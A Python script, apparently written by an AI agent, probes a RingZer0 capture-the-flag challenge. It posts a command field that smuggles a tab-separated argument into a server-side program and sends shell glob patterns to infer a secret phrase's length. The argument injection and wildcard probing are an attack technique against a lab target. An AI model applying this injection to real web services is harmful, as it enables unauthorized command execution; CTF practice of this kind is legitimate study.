#!/usr/bin/env python3
from __future__ import annotations

import html
import re
import urllib.parse
from pathlib import Path
from urllib.error import HTTPError
from urllib.request import Request, urlopen


URL = "http://challenges.ringzer0ctf.com:10346/make.php"
OUT = Path(__file__).resolve().parent / "probe_glob_promo_output"


def post_arg(arg: str) -> str:
    raw = ("command=" + urllib.parse.quote("/h0h0h0/mkgf", safe="/") + "%09" + urllib.parse.quote(arg, safe="[]!-~")).encode()
    req = Request(
        URL,
        data=raw,
        headers={"Content-Type": "application/x-www-form-urlencoded", "User-Agent": "codex-ctf-glob/1.0"},
    )
    try:
        with urlopen(req, timeout=15) as resp:
            body = resp.read().decode("utf-8", "replace")
    except HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
    m = re.search(r"<pre>(.*?)</pre>", body, flags=re.S | re.I)
    return html.unescape(re.sub(r"<.*?>", "", m.group(1))).strip() if m else ""


def main() -> int:
    OUT.mkdir(exist_ok=True)
    phrase = "santaandelvesbelieveinyou"
    cases = [
        ("literal-known-bad", phrase),
        ("any-printable-phrase-len", "[!-~]" * len(phrase)),
        ("any-printable-len-minus1", "[!-~]" * (len(phrase) - 1)),
        ("any-printable-len-plus1", "[!-~]" * (len(phrase) + 1)),
        ("letters-broad-phrase-len", "[`-{]" * len(phrase)),
        ("not-slash-printable-phrase-len", "[!-~]" * len(phrase)),
    ]
    for name, arg in cases:
        out = post_arg(arg)
        (OUT / f"{name}.txt").write_text(out + "\n", encoding="utf-8")
        print(f"=== {name} len={len(arg)} arg={arg[:80]} ===")
        print(out or "(empty)")
        print()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
